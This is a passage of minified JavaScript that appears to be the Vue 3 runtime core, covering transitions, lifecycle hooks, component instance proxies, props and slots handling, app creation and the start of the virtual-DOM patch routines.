    isMounted: !1,
    isLeaving: !1,
    isUnmounting: !1,
    leavingVNodes: new Map(),
  };
  return (
    Na(() => {
      e.isMounted = !0;
    }),
    Ra(() => {
      e.isUnmounting = !0;
    }),
    e
  );
}
const Ze = [Function, Array],
  z0 = {
    name: "BaseTransition",
    props: {
      mode: String,
      appear: Boolean,
      persisted: Boolean,
      onBeforeEnter: Ze,
      onEnter: Ze,
      onAfterEnter: Ze,
      onEnterCancelled: Ze,
      onBeforeLeave: Ze,
      onLeave: Ze,
      onAfterLeave: Ze,
      onLeaveCancelled: Ze,
      onBeforeAppear: Ze,
      onAppear: Ze,
      onAfterAppear: Ze,
      onAppearCancelled: Ze,
    },
    setup(e, { slots: t }) {
      const r = I2(),
        n = $0();
      let o;
      return () => {
        const i = t.default && Sa(t.default(), !0);
        if (!i || !i.length) return;
        let a = i[0];
        if (i.length > 1) {
          for (const j of i)
            if (j.type !== Ye) {
              a = j;
              break;
            }
        }
        const l = Y(e),
          { mode: c } = l;
        if (n.isLeaving) return Eo(a);
        const f = Hs(a);
        if (!f) return Eo(a);
        const u = Jo(f, l, n, r);
        Qo(f, u);
        const g = r.subTree,
          m = g && Hs(g);
        let x = !1;
        const { getTransitionKey: A } = f.type;
        if (A) {
          const j = A();
          o === void 0 ? (o = j) : j !== o && ((o = j), (x = !0));
        }
        if (m && m.type !== Ye && (!$t(f, m) || x)) {
          const j = Jo(m, l, n, r);
          if ((Qo(m, j), c === "out-in"))
            return (
              (n.isLeaving = !0),
              (j.afterLeave = () => {
                (n.isLeaving = !1), r.update();
              }),
              Eo(a)
            );
          c === "in-out" &&
            f.type !== Ye &&
            (j.delayLeave = (M, T, $) => {
              const K = Ia(n, m);
              (K[String(m.key)] = m),
                (M._leaveCb = () => {
                  T(), (M._leaveCb = void 0), delete u.delayedLeave;
                }),
                (u.delayedLeave = $);
            });
        }
        return a;
      };
    },
  },
  U0 = z0;
function Ia(e, t) {
  const { leavingVNodes: r } = e;
  let n = r.get(t.type);
  return n || ((n = Object.create(null)), r.set(t.type, n)), n;
}
function Jo(e, t, r, n) {
  const {
      appear: o,
      mode: i,
      persisted: a = !1,
      onBeforeEnter: l,
      onEnter: c,
      onAfterEnter: f,
      onEnterCancelled: u,
      onBeforeLeave: g,
      onLeave: m,
      onAfterLeave: x,
      onLeaveCancelled: A,
      onBeforeAppear: j,
      onAppear: M,
      onAfterAppear: T,
      onAppearCancelled: $,
    } = t,
    K = String(e.key),
    X = Ia(r, e),
    ge = (W, fe) => {
      W && Xe(W, n, 9, fe);
    },
    Ie = (W, fe) => {
      const pe = fe[1];
      ge(W, fe),
        H(W) ? W.every((Le) => Le.length <= 1) && pe() : W.length <= 1 && pe();
    },
    He = {
      mode: i,
      persisted: a,
      beforeEnter(W) {
        let fe = l;
        if (!r.isMounted)
          if (o) fe = j || l;
          else return;
        W._leaveCb && W._leaveCb(!0);
        const pe = X[K];
        pe && $t(e, pe) && pe.el._leaveCb && pe.el._leaveCb(), ge(fe, [W]);
      },
      enter(W) {
        let fe = c,
          pe = f,
          Le = u;
        if (!r.isMounted)
          if (o) (fe = M || c), (pe = T || f), (Le = $ || u);
          else return;
        let ke = !1;
        const Qe = (W._enterCb = (_t) => {
          ke ||
            ((ke = !0),
            _t ? ge(Le, [W]) : ge(pe, [W]),
            He.delayedLeave && He.delayedLeave(),
            (W._enterCb = void 0));
        });
        fe ? Ie(fe, [W, Qe]) : Qe();
      },
      leave(W, fe) {
        const pe = String(e.key);
        if ((W._enterCb && W._enterCb(!0), r.isUnmounting)) return fe();
        ge(g, [W]);
        let Le = !1;
        const ke = (W._leaveCb = (Qe) => {
          Le ||
            ((Le = !0),
            fe(),
            Qe ? ge(A, [W]) : ge(x, [W]),
            (W._leaveCb = void 0),
            X[pe] === e && delete X[pe]);
        });
        (X[pe] = e), m ? Ie(m, [W, ke]) : ke();
      },
      clone(W) {
        return Jo(W, t, r, n);
      },
    };
  return He;
}
function Eo(e) {
  if (to(e)) return (e = Pt(e)), (e.children = null), e;
}
function Hs(e) {
  return to(e) ? (e.children ? e.children[0] : void 0) : e;
}
function Qo(e, t) {
  e.shapeFlag & 6 && e.component
    ? Qo(e.component.subTree, t)
    : e.shapeFlag & 128
      ? ((e.ssContent.transition = t.clone(e.ssContent)),
        (e.ssFallback.transition = t.clone(e.ssFallback)))
      : (e.transition = t);
}
function Sa(e, t = !1, r) {
  let n = [],
    o = 0;
  for (let i = 0; i < e.length; i++) {
    let a = e[i];
    const l = r == null ? a.key : String(r) + String(a.key != null ? a.key : i);
    a.type === Fe
      ? (a.patchFlag & 128 && o++, (n = n.concat(Sa(a.children, t, l))))
      : (t || a.type !== Ye) && n.push(l != null ? Pt(a, { key: l }) : a);
  }
  if (o > 1) for (let i = 0; i < n.length; i++) n[i].patchFlag = -2;
  return n;
}
function Ta(e) {
  return z(e) ? { setup: e, name: e.name } : e;
}
const Or = (e) => !!e.type.__asyncLoader,
  to = (e) => e.type.__isKeepAlive;
function V0(e, t) {
  Ma(e, "a", t);
}
function W0(e, t) {
  Ma(e, "da", t);
}
function Ma(e, t, r = ye) {
  const n =
    e.__wdc ||
    (e.__wdc = () => {
      let o = r;
      for (; o; ) {
        if (o.isDeactivated) return;
        o = o.parent;
      }
      return e();
    });
  if ((ro(t, n, r), r)) {
    let o = r.parent;
    for (; o && o.parent; )
      to(o.parent.vnode) && K0(n, t, r, o), (o = o.parent);
  }
}
function K0(e, t, r, n) {
  const o = ro(t, e, n, !0);
  ja(() => {
    Mi(n[t], o);
  }, r);
}
function ro(e, t, r = ye, n = !1) {
  if (r) {
    const o = r[e] || (r[e] = []),
      i =
        t.__weh ||
        (t.__weh = (...a) => {
          if (r.isUnmounted) return;
          br(), dr(r);
          const l = Xe(t, r, e, a);
          return Zt(), wr(), l;
        });
    return n ? o.unshift(i) : o.push(i), i;
  }
}
const Ct =
    (e) =>
    (t, r = ye) =>
      (!Kr || e === "sp") && ro(e, t, r),
  Z0 = Ct("bm"),
  Na = Ct("m"),
  q0 = Ct("bu"),
  G0 = Ct("u"),
  Ra = Ct("bum"),
  ja = Ct("um"),
  X0 = Ct("sp"),
  Y0 = Ct("rtg"),
  J0 = Ct("rtc");
function Q0(e, t = ye) {
  ro("ec", e, t);
}
function mn(e, t) {
  const r = Te;
  if (r === null) return e;
  const n = oo(r) || r.proxy,
    o = e.dirs || (e.dirs = []);
  for (let i = 0; i < t.length; i++) {
    let [a, l, c, f = ae] = t[i];
    z(a) && (a = { mounted: a, updated: a }),
      a.deep && Ut(l),
      o.push({
        dir: a,
        instance: n,
        value: l,
        oldValue: void 0,
        arg: c,
        modifiers: f,
      });
  }
  return e;
}
function Bt(e, t, r, n) {
  const o = e.dirs,
    i = t && t.dirs;
  for (let a = 0; a < o.length; a++) {
    const l = o[a];
    i && (l.oldValue = i[a].value);
    let c = l.dir[n];
    c && (br(), Xe(c, r, 8, [e.el, l, e, t]), wr());
  }
}
const Pa = "components";
function ei(e, t) {
  return t2(Pa, e, !0, t) || e;
}
const e2 = Symbol();
function t2(e, t, r = !0, n = !1) {
  const o = Te || ye;
  if (o) {
    const i = o.type;
    if (e === Pa) {
      const l = R2(i, !1);
      if (l && (l === t || l === pt(t) || l === Xn(pt(t)))) return i;
    }
    const a = $s(o[e] || i[e], t) || $s(o.appContext[e], t);
    return !a && n ? i : a;
  }
}
function $s(e, t) {
  return e && (e[t] || e[pt(t)] || e[Xn(pt(t))]);
}
function r2(e, t, r, n) {
  let o;
  const i = r && r[n];
  if (H(e) || xe(e)) {
    o = new Array(e.length);
    for (let a = 0, l = e.length; a < l; a++)
      o[a] = t(e[a], a, void 0, i && i[a]);
  } else if (typeof e == "number") {
    o = new Array(e);
    for (let a = 0; a < e; a++) o[a] = t(a + 1, a, void 0, i && i[a]);
  } else if (we(e))
    if (e[Symbol.iterator])
      o = Array.from(e, (a, l) => t(a, l, void 0, i && i[l]));
    else {
      const a = Object.keys(e);
      o = new Array(a.length);
      for (let l = 0, c = a.length; l < c; l++) {
        const f = a[l];
        o[l] = t(e[f], f, l, i && i[l]);
      }
    }
  else o = [];
  return r && (r[n] = o), o;
}
function n2(e, t, r = {}, n, o) {
  if (Te.isCE || (Te.parent && Or(Te.parent) && Te.parent.isCE))
    return ve("slot", t === "default" ? null : { name: t }, n && n());
  let i = e[t];
  i && i._c && (i._d = !1), ee();
  const a = i && Oa(i(r)),
    l = Vi(
      Fe,
      { key: r.key || `_${t}` },
      a || (n ? n() : []),
      a && e._ === 1 ? 64 : -2,
    );
  return (
    !o && l.scopeId && (l.slotScopeIds = [l.scopeId + "-s"]),
    i && i._c && (i._d = !0),
    l
  );
}
function Oa(e) {
  return e.some((t) =>
    Rn(t) ? !(t.type === Ye || (t.type === Fe && !Oa(t.children))) : !0,
  )
    ? e
    : null;
}
const ti = (e) => (e ? (qa(e) ? oo(e) || e.proxy : ti(e.parent)) : null),
  Mn = Re(Object.create(null), {
    $: (e) => e,
    $el: (e) => e.vnode.el,
    $data: (e) => e.data,
    $props: (e) => e.props,
    $attrs: (e) => e.attrs,
    $slots: (e) => e.slots,
    $refs: (e) => e.refs,
    $parent: (e) => ti(e.parent),
    $root: (e) => ti(e.root),
    $emit: (e) => e.emit,
    $options: (e) => Ba(e),
    $forceUpdate: (e) => e.f || (e.f = () => wa(e.update)),
    $nextTick: (e) => e.n || (e.n = ba.bind(e.proxy)),
    $watch: (e) => H0.bind(e),
  }),
  o2 = {
    get({ _: e }, t) {
      const {
        ctx: r,
        setupState: n,
        data: o,
        props: i,
        accessCache: a,
        type: l,
        appContext: c,
      } = e;
      let f;
      if (t[0] !== "$") {
        const x = a[t];
        if (x !== void 0)
          switch (x) {
            case 1:
              return n[t];
            case 2:
              return o[t];
            case 4:
              return r[t];
            case 3:
              return i[t];
          }
        else {
          if (n !== ae && q(n, t)) return (a[t] = 1), n[t];
          if (o !== ae && q(o, t)) return (a[t] = 2), o[t];
          if ((f = e.propsOptions[0]) && q(f, t)) return (a[t] = 3), i[t];
          if (r !== ae && q(r, t)) return (a[t] = 4), r[t];
          ri && (a[t] = 0);
        }
      }
      const u = Mn[t];
      let g, m;
      if (u) return t === "$attrs" && We(e, "get", t), u(e);
      if ((g = l.__cssModules) && (g = g[t])) return g;
      if (r !== ae && q(r, t)) return (a[t] = 4), r[t];
      if (((m = c.config.globalProperties), q(m, t))) return m[t];
    },
    set({ _: e }, t, r) {
      const { data: n, setupState: o, ctx: i } = e;
      return o !== ae && q(o, t)
        ? ((o[t] = r), !0)
        : n !== ae && q(n, t)
          ? ((n[t] = r), !0)
          : q(e.props, t) || (t[0] === "$" && t.slice(1) in e)
            ? !1
            : ((i[t] = r), !0);
    },
    has(
      {
        _: {
          data: e,
          setupState: t,
          accessCache: r,
          ctx: n,
          appContext: o,
          propsOptions: i,
        },
      },
      a,
    ) {
      let l;
      return (
        !!r[a] ||
        (e !== ae && q(e, a)) ||
        (t !== ae && q(t, a)) ||
        ((l = i[0]) && q(l, a)) ||
        q(n, a) ||
        q(Mn, a) ||
        q(o.config.globalProperties, a)
      );
    },
    defineProperty(e, t, r) {
      return (
        r.get != null
          ? (e._.accessCache[t] = 0)
          : q(r, "value") && this.set(e, t, r.value, null),
        Reflect.defineProperty(e, t, r)
      );
    },
  };
let ri = !0;
function i2(e) {
  const t = Ba(e),
    r = e.proxy,
    n = e.ctx;
  (ri = !1), t.beforeCreate && zs(t.beforeCreate, e, "bc");
  const {
    data: o,
    computed: i,
    methods: a,
    watch: l,
    provide: c,
    inject: f,
    created: u,
    beforeMount: g,
    mounted: m,
    beforeUpdate: x,
    updated: A,
    activated: j,
    deactivated: M,
    beforeDestroy: T,
    beforeUnmount: $,
    destroyed: K,
    unmounted: X,
    render: ge,
    renderTracked: Ie,
    renderTriggered: He,
    errorCaptured: W,
    serverPrefetch: fe,
    expose: pe,
    inheritAttrs: Le,
    components: ke,
    directives: Qe,
    filters: _t,
  } = t;
  if ((f && s2(f, n, null, e.appContext.config.unwrapInjectedRef), a))
    for (const le in a) {
      const te = a[le];
      z(te) && (n[le] = te.bind(r));
    }
  if (o) {
    const le = o.call(r, r);
    we(le) && (e.data = rn(le));
  }
  if (((ri = !0), i))
    for (const le in i) {
      const te = i[le],
        $e = z(te) ? te.bind(r, r) : z(te.get) ? te.get.bind(r, r) : nt,
        Jt = !z(te) && z(te.set) ? te.set.bind(r) : nt,
        mt = ct({ get: $e, set: Jt });
      Object.defineProperty(n, le, {
        enumerable: !0,
        configurable: !0,
        get: () => mt.value,
        set: (ot) => (mt.value = ot),
      });
    }
  if (l) for (const le in l) Da(l[le], n, r, le);
  if (c) {
    const le = z(c) ? c.call(r) : c;
    Reflect.ownKeys(le).forEach((te) => {
      Ln(te, le[te]);
    });
  }
  u && zs(u, e, "c");
  function be(le, te) {
    H(te) ? te.forEach(($e) => le($e.bind(r))) : te && le(te.bind(r));
  }
  if (
    (be(Z0, g),
    be(Na, m),
    be(q0, x),
    be(G0, A),
    be(V0, j),
    be(W0, M),
    be(Q0, W),
    be(J0, Ie),
    be(Y0, He),
    be(Ra, $),
    be(ja, X),
    be(X0, fe),
    H(pe))
  )
    if (pe.length) {
      const le = e.exposed || (e.exposed = {});
      pe.forEach((te) => {
        Object.defineProperty(le, te, {
          get: () => r[te],
          set: ($e) => (r[te] = $e),
        });
      });
    } else e.exposed || (e.exposed = {});
  ge && e.render === nt && (e.render = ge),
    Le != null && (e.inheritAttrs = Le),
    ke && (e.components = ke),
    Qe && (e.directives = Qe);
}
function s2(e, t, r = nt, n = !1) {
  H(e) && (e = ni(e));
  for (const o in e) {
    const i = e[o];
    let a;
    we(i)
      ? "default" in i
        ? (a = Nt(i.from || o, i.default, !0))
        : (a = Nt(i.from || o))
      : (a = Nt(i)),
      Se(a) && n
        ? Object.defineProperty(t, o, {
            enumerable: !0,
            configurable: !0,
            get: () => a.value,
            set: (l) => (a.value = l),
          })
        : (t[o] = a);
  }
}
function zs(e, t, r) {
  Xe(H(e) ? e.map((n) => n.bind(t.proxy)) : e.bind(t.proxy), t, r);
}
function Da(e, t, r, n) {
  const o = n.includes(".") ? Aa(r, n) : () => r[n];
  if (xe(e)) {
    const i = t[e];
    z(i) && kn(o, i);
  } else if (z(e)) kn(o, e.bind(r));
  else if (we(e))
    if (H(e)) e.forEach((i) => Da(i, t, r, n));
    else {
      const i = z(e.handler) ? e.handler.bind(r) : t[e.handler];
      z(i) && kn(o, i, e);
    }
}
function Ba(e) {
  const t = e.type,
    { mixins: r, extends: n } = t,
    {
      mixins: o,
      optionsCache: i,
      config: { optionMergeStrategies: a },
    } = e.appContext,
    l = i.get(t);
  let c;
  return (
    l
      ? (c = l)
      : !o.length && !r && !n
        ? (c = t)
        : ((c = {}),
          o.length && o.forEach((f) => Nn(c, f, a, !0)),
          Nn(c, t, a)),
    i.set(t, c),
    c
  );
}
function Nn(e, t, r, n = !1) {
  const { mixins: o, extends: i } = t;
  i && Nn(e, i, r, !0), o && o.forEach((a) => Nn(e, a, r, !0));
  for (const a in t)
    if (!(n && a === "expose")) {
      const l = a2[a] || (r && r[a]);
      e[a] = l ? l(e[a], t[a]) : t[a];
    }
  return e;
}
const a2 = {
  data: Us,
  props: Ht,
  emits: Ht,
  methods: Ht,
  computed: Ht,
  beforeCreate: je,
  created: je,
  beforeMount: je,
  mounted: je,
  beforeUpdate: je,
  updated: je,
  beforeDestroy: je,
  beforeUnmount: je,
  destroyed: je,
  unmounted: je,
  activated: je,
  deactivated: je,
  errorCaptured: je,
  serverPrefetch: je,
  components: Ht,
  directives: Ht,
  watch: c2,
  provide: Us,
  inject: l2,
};
function Us(e, t) {
  return t
    ? e
      ? function () {
          return Re(
            z(e) ? e.call(this, this) : e,
            z(t) ? t.call(this, this) : t,
          );
        }
      : t
    : e;
}
function l2(e, t) {
  return Ht(ni(e), ni(t));
}
function ni(e) {
  if (H(e)) {
    const t = {};
    for (let r = 0; r < e.length; r++) t[e[r]] = e[r];
    return t;
  }
  return e;
}
function je(e, t) {
  return e ? [...new Set([].concat(e, t))] : t;
}
function Ht(e, t) {
  return e ? Re(Re(Object.create(null), e), t) : t;
}
function c2(e, t) {
  if (!e) return t;
  if (!t) return e;
  const r = Re(Object.create(null), e);
  for (const n in t) r[n] = je(e[n], t[n]);
  return r;
}
function f2(e, t, r, n = !1) {
  const o = {},
    i = {};
  In(i, no, 1), (e.propsDefaults = Object.create(null)), Fa(e, t, o, i);
  for (const a in e.propsOptions[0]) a in o || (o[a] = void 0);
  r ? (e.props = n ? o : x0(o)) : e.type.props ? (e.props = o) : (e.props = i),
    (e.attrs = i);
}
function h2(e, t, r, n) {
  const {
      props: o,
      attrs: i,
      vnode: { patchFlag: a },
    } = e,
    l = Y(o),
    [c] = e.propsOptions;
  let f = !1;
  if ((n || a > 0) && !(a & 16)) {
    if (a & 8) {
      const u = e.vnode.dynamicProps;
      for (let g = 0; g < u.length; g++) {
        let m = u[g];
        if (eo(e.emitsOptions, m)) continue;
        const x = t[m];
        if (c)
          if (q(i, m)) x !== i[m] && ((i[m] = x), (f = !0));
          else {
            const A = pt(m);
            o[A] = oi(c, l, A, x, e, !1);
          }
        else x !== i[m] && ((i[m] = x), (f = !0));
      }
    }
  } else {
    Fa(e, t, o, i) && (f = !0);
    let u;
    for (const g in l)
      (!t || (!q(t, g) && ((u = mr(g)) === g || !q(t, u)))) &&
        (c
          ? r &&
            (r[g] !== void 0 || r[u] !== void 0) &&
            (o[g] = oi(c, l, g, void 0, e, !0))
          : delete o[g]);
    if (i !== l)
      for (const g in i) (!t || (!q(t, g) && !0)) && (delete i[g], (f = !0));
  }
  f && vt(e, "set", "$attrs");
}
function Fa(e, t, r, n) {
  const [o, i] = e.propsOptions;
  let a = !1,
    l;
  if (t)
    for (let c in t) {
      if (Cn(c)) continue;
      const f = t[c];
      let u;
      o && q(o, (u = pt(c)))
        ? !i || !i.includes(u)
          ? (r[u] = f)
          : ((l || (l = {}))[u] = f)
        : eo(e.emitsOptions, c) ||
          ((!(c in n) || f !== n[c]) && ((n[c] = f), (a = !0)));
    }
  if (i) {
    const c = Y(r),
      f = l || ae;
    for (let u = 0; u < i.length; u++) {
      const g = i[u];
      r[g] = oi(o, c, g, f[g], e, !q(f, g));
    }
  }
  return a;
}
function oi(e, t, r, n, o, i) {
  const a = e[r];
  if (a != null) {
    const l = q(a, "default");
    if (l && n === void 0) {
      const c = a.default;
      if (a.type !== Function && z(c)) {
        const { propsDefaults: f } = o;
        r in f ? (n = f[r]) : (dr(o), (n = f[r] = c.call(null, t)), Zt());
      } else n = c;
    }
    a[0] &&
      (i && !l ? (n = !1) : a[1] && (n === "" || n === mr(r)) && (n = !0));
  }
  return n;
}
function Ha(e, t, r = !1) {
  const n = t.propsCache,
    o = n.get(e);
  if (o) return o;
  const i = e.props,
    a = {},
    l = [];
  let c = !1;
  if (!z(e)) {
    const u = (g) => {
      c = !0;
      const [m, x] = Ha(g, t, !0);
      Re(a, m), x && l.push(...x);
    };
    !r && t.mixins.length && t.mixins.forEach(u),
      e.extends && u(e.extends),
      e.mixins && e.mixins.forEach(u);
  }
  if (!i && !c) return n.set(e, ar), ar;
  if (H(i))
    for (let u = 0; u < i.length; u++) {
      const g = pt(i[u]);
      Vs(g) && (a[g] = ae);
    }
  else if (i)
    for (const u in i) {
      const g = pt(u);
      if (Vs(g)) {
        const m = i[u],
          x = (a[g] = H(m) || z(m) ? { type: m } : m);
        if (x) {
          const A = Zs(Boolean, x.type),
            j = Zs(String, x.type);
          (x[0] = A > -1),
            (x[1] = j < 0 || A < j),
            (A > -1 || q(x, "default")) && l.push(g);
        }
      }
    }
  const f = [a, l];
  return n.set(e, f), f;
}
function Vs(e) {
  return e[0] !== "$";
}
function Ws(e) {
  const t = e && e.toString().match(/^\s*function (\w+)/);
  return t ? t[1] : e === null ? "null" : "";
}
function Ks(e, t) {
  return Ws(e) === Ws(t);
}
function Zs(e, t) {
  return H(t) ? t.findIndex((r) => Ks(r, e)) : z(t) && Ks(t, e) ? 0 : -1;
}
const $a = (e) => e[0] === "_" || e === "$stable",
  zi = (e) => (H(e) ? e.map(lt) : [lt(e)]),
  u2 = (e, t, r) => {
    if (t._n) return t;
    const n = ka((...o) => zi(t(...o)), r);
    return (n._c = !1), n;
  },
  za = (e, t, r) => {
    const n = e._ctx;
    for (const o in e) {
      if ($a(o)) continue;
      const i = e[o];
      if (z(i)) t[o] = u2(o, i, n);
      else if (i != null) {
        const a = zi(i);
        t[o] = () => a;
      }
    }
  },
  Ua = (e, t) => {
    const r = zi(t);
    e.slots.default = () => r;
  },
  d2 = (e, t) => {
    if (e.vnode.shapeFlag & 32) {
      const r = t._;
      r ? ((e.slots = Y(t)), In(t, "_", r)) : za(t, (e.slots = {}));
    } else (e.slots = {}), t && Ua(e, t);
    In(e.slots, no, 1);
  },
  p2 = (e, t, r) => {
    const { vnode: n, slots: o } = e;
    let i = !0,
      a = ae;
    if (n.shapeFlag & 32) {
      const l = t._;
      l
        ? r && l === 1
          ? (i = !1)
          : (Re(o, t), !r && l === 1 && delete o._)
        : ((i = !t.$stable), za(t, o)),
        (a = t);
    } else t && (Ua(e, t), (a = { default: 1 }));
    if (i) for (const l in o) !$a(l) && !(l in a) && delete o[l];
  };
function Va() {
  return {
    app: null,
    config: {
      isNativeTag: $c,
      performance: !1,
      globalProperties: {},
      optionMergeStrategies: {},
      errorHandler: void 0,
      warnHandler: void 0,
      compilerOptions: {},
    },
    mixins: [],
    components: {},
    directives: {},
    provides: Object.create(null),
    optionsCache: new WeakMap(),
    propsCache: new WeakMap(),
    emitsCache: new WeakMap(),
  };
}
let g2 = 0;
function m2(e, t) {
  return function (n, o = null) {
    z(n) || (n = Object.assign({}, n)), o != null && !we(o) && (o = null);
    const i = Va(),
      a = new Set();
    let l = !1;
    const c = (i.app = {
      _uid: g2++,
      _component: n,
      _props: o,
      _container: null,
      _context: i,
      _instance: null,
      version: P2,
      get config() {
        return i.config;
      },
      set config(f) {},
      use(f, ...u) {
        return (
          a.has(f) ||
            (f && z(f.install)
              ? (a.add(f), f.install(c, ...u))
              : z(f) && (a.add(f), f(c, ...u))),
          c
        );
      },
      mixin(f) {
        return i.mixins.includes(f) || i.mixins.push(f), c;
      },
      component(f, u) {
        return u ? ((i.components[f] = u), c) : i.components[f];
      },
      directive(f, u) {
        return u ? ((i.directives[f] = u), c) : i.directives[f];
      },
      mount(f, u, g) {
        if (!l) {
          const m = ve(n, o);
          return (
            (m.appContext = i),
            u && t ? t(m, f) : e(m, f, g),
            (l = !0),
            (c._container = f),
            (f.__vue_app__ = c),
            oo(m.component) || m.component.proxy
          );
        }
      },
      unmount() {
        l && (e(null, c._container), delete c._container.__vue_app__);
      },
      provide(f, u) {
        return (i.provides[f] = u), c;
      },
    });
    return c;
  };
}
function ii(e, t, r, n, o = !1) {
  if (H(e)) {
    e.forEach((m, x) => ii(m, t && (H(t) ? t[x] : t), r, n, o));
    return;
  }
  if (Or(n) && !o) return;
  const i = n.shapeFlag & 4 ? oo(n.component) || n.component.proxy : n.el,
    a = o ? null : i,
    { i: l, r: c } = e,
    f = t && t.r,
    u = l.refs === ae ? (l.refs = {}) : l.refs,
    g = l.setupState;
  if (
    (f != null &&
      f !== c &&
      (xe(f)
        ? ((u[f] = null), q(g, f) && (g[f] = null))
        : Se(f) && (f.value = null)),
    z(c))
  )
    Mt(c, l, 12, [a, u]);
  else {
    const m = xe(c),
      x = Se(c);
    if (m || x) {
      const A = () => {
        if (e.f) {
          const j = m ? u[c] : c.value;
          o
            ? H(j) && Mi(j, i)
            : H(j)
              ? j.includes(i) || j.push(i)
              : m
                ? ((u[c] = [i]), q(g, c) && (g[c] = u[c]))
                : ((c.value = [i]), e.k && (u[e.k] = c.value));
        } else
          m
            ? ((u[c] = a), q(g, c) && (g[c] = a))
            : x && ((c.value = a), e.k && (u[e.k] = a));
      };
      a ? ((A.id = -1), De(A, r)) : A();
    }
  }
}
const De = F0;
function b2(e) {
  return w2(e);
}
function w2(e, t) {
  const r = Zc();
  r.__VUE__ = !0;
  const {
      insert: n,
      remove: o,
      patchProp: i,
      createElement: a,
      createText: l,
      createComment: c,
      setText: f,
      setElementText: u,
      parentNode: g,
      nextSibling: m,
      setScopeId: x = nt,
      cloneNode: A,
      insertStaticContent: j,
    } = e,
    M = (
      h,
      d,
      b,
      v = null,
      y = null,
      L = null,
      S = !1,
      _ = null,
      k = !!d.dynamicChildren,
    ) => {
      if (h === d) return;
      h && !$t(h, d) && ((v = P(h)), Ke(h, y, L, !0), (h = null)),
        d.patchFlag === -2 && ((k = !1), (d.dynamicChildren = null));
      const { type: C, ref: O, shapeFlag: N } = d;
      switch (C) {
        case Ui:
          T(h, d, b, v);
          break;
        case Ye:
          $(h, d, b, v);
          break;
        case En:
          h == null && K(d, b, v, S);
          break;
        case Fe:
          Qe(h, d, b, v, y, L, S, _, k);
          break;
        default:
          N & 1
            ? Ie(h, d, b, v, y, L, S, _, k)
            : N & 6
              ? _t(h, d, b, v, y, L, S, _, k)
              : (N & 64 || N & 128) && C.process(h, d, b, v, y, L, S, _, k, ce);
      }
      O != null && y && ii(O, h && h.ref, L, d || h, !d);
    },
    T = (h, d, b, v) => {
      if (h == null) n((d.el = l(d.children)), b, v);
      else {
        const y = (d.el = h.el);
        d.children !== h.children && f(y, d.children);
      }
    },
    $ = (h, d, b, v) => {
      h == null ? n((d.el = c(d.children || "")), b, v) : (d.el = h.el);
    },
    K = (h, d, b, v) => {
      [h.el, h.anchor] = j(h.children, d, b, v, h.el, h.anchor);
    },
    X = ({ el: h, anchor: d }, b, v) => {
      let y;
      for (; h && h !== d; ) (y = m(h)), n(h, b, v), (h = y);
      n(d, b, v);
    },
    ge = ({ el: h, anchor: d }) => {
      let b;
      for (; h && h !== d; ) (b = m(h)), o(h), (h = b);
      o(d);
    },
    Ie = (h, d, b, v, y, L, S, _, k) => {
      (S = S || d.type === "svg"),
        h == null ? He(d, b, v, y, L, S, _, k) : pe(h, d, y, L, S, _, k);
    },
    He = (h, d, b, v, y, L, S, _) => {
      let k, C;
      const {
        type: O,
        props: N,
        shapeFlag: D,
        transition: F,
        patchFlag: G,
        dirs: ne,
      } = h;
      if (h.el && A !== void 0 && G === -1) k = h.el = A(h.el);
      else {
        if (
          ((k = h.el = a(h.type, L, N && N.is, N)),
          D & 8
            ? u(k, h.children)
            : D & 16 &&
              fe(h.children, k, null, v, y, L && O !== "foreignObject", S, _),
          ne && Bt(h, null, v, "created"),
          N)
        ) {
          for (const he in N)
            he !== "value" &&
              !Cn(he) &&
              i(k, he, null, N[he], L, h.children, v, y, E);
          "value" in N && i(k, "value", null, N.value),
            (C = N.onVnodeBeforeMount) && st(C, v, h);
        }
        W(k, h, h.scopeId, S, v);
      }
      ne && Bt(h, null, v, "beforeMount");
      const oe = (!y || (y && !y.pendingBranch)) && F && !F.persisted;
      oe && F.beforeEnter(k),
        n(k, d, b),
        ((C = N && N.onVnodeMounted) || oe || ne) &&
          De(() => {
            C && st(C, v, h), oe && F.enter(k), ne && Bt(h, null, v, "mounted");
          }, y);
    },
    W = (h, d, b, v, y) => {
      if ((b && x(h, b), v)) for (let L = 0; L < v.length; L++) x(h, v[L]);
      if (y) {
        let L = y.subTree;
        if (d === L) {
          const S = y.vnode;
          W(h, S, S.scopeId, S.slotScopeIds, y.parent);
        }
      }
    },
    fe = (h, d, b, v, y, L, S, _, k = 0) => {
      for (let C = k; C < h.length; C++) {
        const O = (h[C] = _ ? It(h[C]) : lt(h[C]));
        M(null, O, d, b, v, y, L, S, _);
      }
    },
    pe = (h, d, b, v, y, L, S) => {
      const _ = (d.el = h.el);
      let { patchFlag: k, dynamicChildren: C, dirs: O } = d;
      k |= h.patchFlag & 16;
      const N = h.props || ae,
        D = d.props || ae;
      let F;
      b && Ft(b, !1),
        (F = D.onVnodeBeforeUpdate) && st(F, b, d, h),
        O && Bt(d, h, b, "beforeUpdate"),
        b && Ft(b, !0);
      const G = y && d.type !== "foreignObject";
      if (
        (C
          ? Le(h.dynamicChildren, C, _, b, v, G, L)
          : S || $e(h, d, _, null, b, v, G, L, !1),
        k > 0)
      ) {
        if (k & 16) ke(_, d, N, D, b, v, y);
        else if (
          (k & 2 && N.class !== D.class && i(_, "class", null, D.class, y),
          k & 4 && i(_, "style", N.style, D.style, y),
          k & 8)
        ) {
          const ne = d.dynamicProps;
          for (let oe = 0; oe < ne.length; oe++) {
            const he = ne[oe],
              et = N[he],
              Qt = D[he];
            (Qt !== et || he === "value") &&
              i(_, he, et, Qt, y, h.children, b, v, E);
          }
        }
        k & 1 && h.children !== d.children && u(_, d.children);
      } else !S && C == null && ke(_, d, N, D, b, v, y);
      ((F = D.onVnodeUpdated) || O) &&
        De(() => {
          F && st(F, b, d, h), O && Bt(d, h, b, "updated");
        }, v);
    },
    Le = (h, d, b, v, y, L, S) => {
      for (let _ = 0; _ < d.length; _++) {
        const k = h[_],
          C = d[_],
          O =
            k.el && (k.type === Fe || !$t(k, C) || k.shapeFlag & 70)
              ? g(k.el)
              : b;
        M(k, C, O, null, v, y, L, S, !0);
      }
    },
    ke = (h, d, b, v, y, L, S) => {
      if (b !== v) {
        for (const _ in v) {
          if (Cn(_)) continue;
          const k = v[_],
            C = b[_];
          k !== C && _ !== "value" && i(h, _, C, k, S, d.children, y, L, E);
        }
        if (b !== ae)
          for (const _ in b)
            !Cn(_) && !(_ in v) && i(h, _, b[_], null, S, d.children, y, L, E);
        "value" in v && i(h, "value", b.value, v.value);
      }
    },
    Qe = (h, d, b, v, y, L, S, _, k) => {
      const C = (d.el = h ? h.el : l("")),
        O = (d.anchor = h ? h.anchor : l(""));
